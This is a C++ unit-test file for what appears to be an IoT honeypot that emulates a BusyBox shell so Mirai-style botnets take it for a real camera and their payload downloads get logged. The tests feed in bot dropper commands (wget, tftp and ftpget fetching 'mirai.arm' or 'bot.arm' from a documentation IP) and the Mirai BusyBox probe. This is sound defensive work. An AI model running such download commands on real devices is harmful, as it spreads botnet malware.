// The BusyBox persona: the command set a Telnet session gets, and the two
// shell details an IoT botnet fingerprints a device by, the prompt and the
// message an unknown command gives.

#include <arapuca/ssh/shell.hpp>
#include <arapuca/ssh/vfs.hpp>
#include <arapuca/telnet/busybox.hpp>

#include <gtest/gtest.h>

#include <string>

namespace {

using arapuca::ssh::Persona;
using arapuca::ssh::Shell;
using arapuca::ssh::ShellContext;

Shell make_shell() {
    static const auto kRegistry = arapuca::telnet::busybox_registry();
    ShellContext context;
    context.persona = Persona::Busybox;
    context.cwd = "/";
    context.hostname = "LocalHost";
    context.vfs =
        arapuca::ssh::Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/telnet_filesystem.yaml");
    return {kRegistry, std::move(context)};
}

TEST(BusyboxShell, PromptIsBusyboxNotBash) {
    const Shell shell = make_shell();
    EXPECT_EQ(shell.prompt(), "/ # ");
}

TEST(BusyboxShell, UnknownCommandSaysNotFoundNotBash) {
    Shell shell = make_shell();
    const auto result = shell.execute("definitely-not-a-command");
    EXPECT_NE(result.output.find("not found"), std::string::npos);
    EXPECT_EQ(result.output.find("bash"), std::string::npos);
}

TEST(BusyboxShell, BusyboxAppletProbeIsTheMiraiFingerprint) {
    Shell shell = make_shell();
    // Mirai sends a random token and reads back "<token>: applet not found".
    const auto result = shell.execute("/bin/busybox ECCHI");
    EXPECT_NE(result.output.find("ECCHI: applet not found"), std::string::npos);
}

TEST(BusyboxShell, UnameReportsAnEmbeddedArm) {
    Shell shell = make_shell();
    const auto result = shell.execute("uname -a");
    EXPECT_NE(result.output.find("armv5tejl"), std::string::npos);
    EXPECT_EQ(result.output.find("Ubuntu"), std::string::npos);
    EXPECT_EQ(shell.execute("uname -m").output, "armv5tejl\n");
    EXPECT_EQ(shell.execute("uname -r").output, "3.4.35\n");
    const auto hostname = shell.execute("hostname").output;
    EXPECT_EQ(shell.execute("uname -mn").output,
              hostname.substr(0, hostname.size() - 1) + " armv5tejl\n");
    EXPECT_NE(shell.execute("uname -z").status, 0);
}

TEST(BusyboxShell, BannerHelpListsSimulatedBuiltins) {
    Shell shell = make_shell();
    const auto result = shell.execute("help");
    EXPECT_EQ(result.status, 0);
    // ash 1.19's own table, not a short list of a few names.
    EXPECT_NE(result.output.find("\t. : [ [[ alias bg break cd chdir command"), std::string::npos);
}

TEST(BusyboxShell, WgetUrlIsCapturedForTheEngine) {
    Shell shell = make_shell();
    const auto result = shell.execute("wget http://203.0.113.9/arm7");
    ASSERT_EQ(result.urls.size(), 1U);
    EXPECT_EQ(result.urls.front(), "http://203.0.113.9/arm7");
}

TEST(BusyboxShell, TftpHostAndFileBecomeACaptureUrl) {
    Shell shell = make_shell();
    // tftp carries no scheme in its arguments; the handler builds the URL.
    const auto result = shell.execute("tftp -r mirai.arm -g 203.0.113.9");
    ASSERT_EQ(result.urls.size(), 1U);
    EXPECT_EQ(result.urls.front(), "tftp://203.0.113.9/mirai.arm");
}

TEST(BusyboxShell, TftpOptionValuesAreNotTheHost) {
    Shell shell = make_shell();
    // -l names the local file and a trailing operand is the port: neither is
    // the server.
    const auto result = shell.execute("cd /tmp; tftp -g -l x.bin -r mirai.arm 203.0.113.9 69");
    ASSERT_EQ(result.urls.size(), 1U);
    EXPECT_EQ(result.urls.front(), "tftp://203.0.113.9/mirai.arm");
    EXPECT_EQ(shell.execute("ls x.bin").status, 0);
}

TEST(BusyboxShell, FtpgetCredentialsAreNotTheHost) {
    Shell shell = make_shell();
    const auto result = shell.execute("cd /tmp; ftpget -u anon -p x 203.0.113.9 bot /pub/bot.arm");
    ASSERT_EQ(result.urls.size(), 1U);
    EXPECT_EQ(result.urls.front(), "ftp://203.0.113.9//pub/bot.arm");
    EXPECT_EQ(shell.execute("ls bot").status, 0);
    const auto short_form = shell.execute("ftpget 203.0.113.9 /pub/b2.arm");
    ASSERT_EQ(short_form.urls.size(), 1U);
    EXPECT_EQ(shell.execute("ls b2.arm").status, 0);
}

// The applet wrapper's own refusals: a missing operand, an option the
// applet does not take, an option with no value, --help, and an unknown
// long option all answer in BusyBox's words, with its usage and status.
TEST(BusyboxShell, AppletArgumentErrorsAreBusyboxsOwn) {
    Shell shell = make_shell();
    const auto tftp_bare = shell.execute("tftp");
    EXPECT_EQ(1, tftp_bare.status);
    EXPECT_TRUE(tftp_bare.output.starts_with("BusyBox v1.19.4")) << tftp_bare.output;
    EXPECT_NE(tftp_bare.output.find("Usage: tftp [OPTIONS] HOST [PORT]"), std::string::npos);
    const auto tftp_bad = shell.execute("tftp -z 203.0.113.9");
    EXPECT_EQ(1, tftp_bad.status);
    EXPECT_NE(tftp_bad.output.find("tftp: invalid option -- 'z'"), std::string::npos);
    const auto ftp_short = shell.execute("ftpget 203.0.113.9");
    EXPECT_EQ(1, ftp_short.status);
    EXPECT_NE(ftp_short.output.find("Usage: ftpget [OPTIONS] HOST [LOCAL_FILE] REMOTE_FILE"),
              std::string::npos);
    const auto ftp_port = shell.execute("ftpget -P");
    EXPECT_EQ(1, ftp_port.status);
    EXPECT_NE(ftp_port.output.find("ftpget: option requires an argument -- 'P'"),
              std::string::npos);
    // --help shows the usage and fails, as BusyBox 1.19 does.
    const auto help = shell.execute("ls --help");
    EXPECT_EQ(1, help.status);
    EXPECT_NE(help.output.find("Usage: ls "), std::string::npos);
    const auto wget_bad = shell.execute("wget --no-such-option http://203.0.113.9/x");
    EXPECT_EQ(1, wget_bad.status);
    EXPECT_NE(wget_bad.output.find("wget: unrecognized option '--no-such-option'"),
              std::string::npos);
    // grep with no pattern is usage, status 2 even in BusyBox.
    EXPECT_EQ(2, shell.execute("grep").status);
    // rm -f with nothing to remove is quiet, as with a glob that matched
    // nothing.
    const auto rm = shell.execute("rm -f");
    EXPECT_EQ("", rm.output);
    EXPECT_EQ(0, rm.status);
}

// tftp and ftpget with nothing to fetch stay silent: no URL, no file, no
// error. A missing host is not a failed download.
TEST(BusyboxShell, DownloadersWithNothingToFetchStaySilent) {
    Shell shell = make_shell();
    EXPECT_TRUE(shell.execute("tftp -g").urls.empty());
    EXPECT_TRUE(shell.execute("tftp -r mirai.arm").urls.empty());
    EXPECT_TRUE(shell.execute("tftp -l x.bin -g 203.0.113.9").urls.empty());
    EXPECT_TRUE(shell.execute("ftpget 203.0.113.9").urls.empty());
    EXPECT_TRUE(shell.execute("ftpget").urls.empty());
    // -b takes a block size, not a host: the URL still names the server.
    const auto sized = shell.execute("tftp -b 512 -r f.bin -g 203.0.113.9");
    ASSERT_EQ(sized.urls.size(), 1U);
    EXPECT_EQ(sized.urls.front(), "tftp://203.0.113.9/f.bin");
    // -P takes the port, not a file: the URL still names host and file.
    // The download lands in the session's directory, so this runs in /tmp:
    // the camera's root is read only.
    const auto ported = shell.execute("cd /tmp; ftpget -P 2121 203.0.113.9 got /pub/got.arm");
    ASSERT_EQ(ported.urls.size(), 1U);
    EXPECT_EQ(ported.urls.front(), "ftp://203.0.113.9//pub/got.arm");
    EXPECT_EQ(shell.execute("ls got").status, 0);
}

TEST(BusyboxShell, MenuWordsAreNotFound) {
    Shell shell = make_shell();
    // A bot sends these to leave a router's menu. The camera has no menu and
    // no such files: its ash says "not found", and a silent success would be
    // a tell.
    for (const char* command : {"enable", "system", "shell", "linuxshell"}) {
        const auto result = shell.execute(command);
        EXPECT_EQ(result.output, std::string("-sh: ") + command + ": not found\n") << command;
        EXPECT_EQ(result.status, 127) << command;
    }
}

TEST(BusyboxShell, BashPersonaIsUnchanged) {
    // The persona field defaults to Bash, and the SSH shell must keep its
    // user@host prompt and its "command not found".
    const auto registry = arapuca::ssh::CommandRegistry::standard();
    ShellContext context;
    context.username = "root";
    context.hostname = "srv-web-03";
    Shell shell(registry, std::move(context));
    EXPECT_EQ(shell.prompt(), "root@srv-web-03:~# ");
    const auto result = shell.execute("nope");
    EXPECT_NE(result.output.find("command not found"), std::string::npos);
}

}  // namespace
